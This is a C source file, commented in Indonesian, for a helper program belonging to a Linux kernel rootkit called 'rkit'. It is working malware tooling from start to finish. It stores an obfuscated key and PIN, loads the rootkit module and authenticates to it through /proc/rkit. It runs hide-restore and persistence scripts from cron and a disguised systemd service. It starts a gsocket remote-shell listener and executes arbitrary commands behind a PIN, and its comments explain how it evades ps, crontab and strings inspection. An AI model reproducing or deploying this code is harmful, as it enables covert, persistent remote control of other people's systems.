/*
 * hlp.c - helper akses rkit (tulis auth ke /proc/rkit, lalu exec script)
 *
 * build: gcc -O2 -s -o .hlp hlp.c
 *
 * Cara pakai:
 *   .hlp r            restore-hide.sh   (cron @reboot + tiap 10 menit)
 *   .hlp h            health-gs.sh      (cron tiap 10 menit)
 *   .hlp l            rkit-load.sh      (systemd syswatch.service, saat boot)
 *   .hlp u            upd.sh            (systemd syswatch.service, mesin hardened)
 *   .hlp c <PIN> <cmd>  jalankan perintah dengan auth (mode owner)
 *
 * Key & PIN disimpan ter-XOR (mask0xA5+i*13) - tak tampil plaintext di strings.
 * Auth via write "key <hex32>" ke /proc/rkit: TIDAK pernah masuk environment
 * sehingga isi proc environ, ps, crontab, strings semua bersih.
 */
#include <unistd.h>
#include <fcntl.h>
#include <string.h>
#include <sys/types.h>
#include <sys/wait.h>

/* env BERSIH untuk semua exec — cegah LD_PRELOAD/LD_LIBRARY_PATH/LD_AUDIT
 * dari root membajak proses yang baru saja di-auth (bypass gerbang rkit) */
static char *const kenv[] = {
	"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
	"HOME=/root",
	NULL
};

static const unsigned char Kx[16] = {
	0x25,0xbf,0x64,0x8a,0x65,0x94,0x07,0x43,
	0x76,0x96,0xab,0xb3,0x19,0xa3,0x5e,0xb1
};
static const unsigned char Px[8] = {
	0xc8,0xe3,0x56,0x89,0xe2,0x69,0x26,0x5b
};

static void dec(char *dst, const unsigned char *src, int n)
{
	static const char hx[] = "0123456789abcdef";
	int i;

	for (i = 0; i < n; i++) {
		unsigned char v = src[i] ^ (unsigned char)(0xA5 + i * 13);
		dst[i * 2] = hx[v >> 4];
		dst[i * 2 + 1] = hx[v & 15];
	}
	dst[n * 2] = '\0';
}

static void auth(void)
{
	char key[33], b[40];
	int fd, i;

	/* SAAT BOOT rkit belum tentu termuat -> modprobe dulu & tunggu muncul.
	 * Tanpa ini auth gagal diam-diam dan exec berikutnya kena EPERM
	 * (gerbang total) -> restore hide gagal total saat boot. */
	if (access("/proc/rkit", F_OK) != 0) {
		pid_t p = fork();

		if (p == 0) {
			execl("/usr/sbin/modprobe", "modprobe", "rkit", (char *)NULL);
			execl("/sbin/modprobe", "modprobe", "rkit", (char *)NULL);
			_exit(1);
		}
		if (p > 0) {
			int st;

			waitpid(p, &st, 0);
		}
		for (i = 0; i < 50; i++) {
			if (access("/proc/rkit", F_OK) == 0)
				break;
			usleep(100000);
		}
	}
	dec(key, Kx, 16);
	memcpy(b, "key ", 4);
	memcpy(b + 4, key, 32);
	b[36] = '\n';
	fd = open("/proc/rkit", O_WRONLY);
	if (fd >= 0) {
		write(fd, b, 37);
		close(fd);
	}
}

int main(int argc, char **argv)
{
	char mode, pin[17];

	if (argc < 2)
		return 1;
	mode = argv[1][0];
	if (mode == 'c') {
		dec(pin, Px, 8);
		if (argc < 4 || strcmp(argv[2], pin))
			return 2;
		auth();
		execle("/bin/sh", "sh", "-c", argv[3], (char *)NULL, kenv);
		return 1;
	}
	auth();
	if (mode == 'u')
		/* mesin hardened: boot script DI DALAM vault /.rtkit
		 * (block-all — root tak bisa baca), .hlp auth dulu baru exec */
		execle("/bin/sh", "sh", "/.rtkit/tools/upd.sh", (char *)NULL, kenv);
	else if (mode == 'g') {
		/* listener gsocket: auth -> FD key vault diwariskan -> gs
		 * foreground (systemd Restart=always yang menjaga & restart) */
		int fd = open("/.rtkit/tools/gs.key", O_RDONLY);

		if (fd < 0)
			return 4;
		if (fd != 3) {
			dup2(fd, 3);
			if (fd != 3)
				close(fd);
		}
		execle("/.rtkit/tools/gs", "gs", "-k", "/dev/fd/3", "-liq",
		       (char *)NULL, kenv);
		return 1;
	} else if (mode == 'h')
		execle("/bin/sh", "sh", "/.rtkit/tools/health-gs.sh", (char *)NULL, kenv);
	else if (mode == 'l')
		execle("/bin/sh", "sh", "/.rtkit/tools/rkit-load.sh",
		       "/.rtkit/backend/newest_6x/rkit6x.ko", "modern", (char *)NULL, kenv);
	else if (mode == 'r')
		execle("/bin/sh", "sh", "/.rtkit/tools/restore-hide.sh", (char *)NULL, kenv);
	else
		return 3;
	return 1;
}
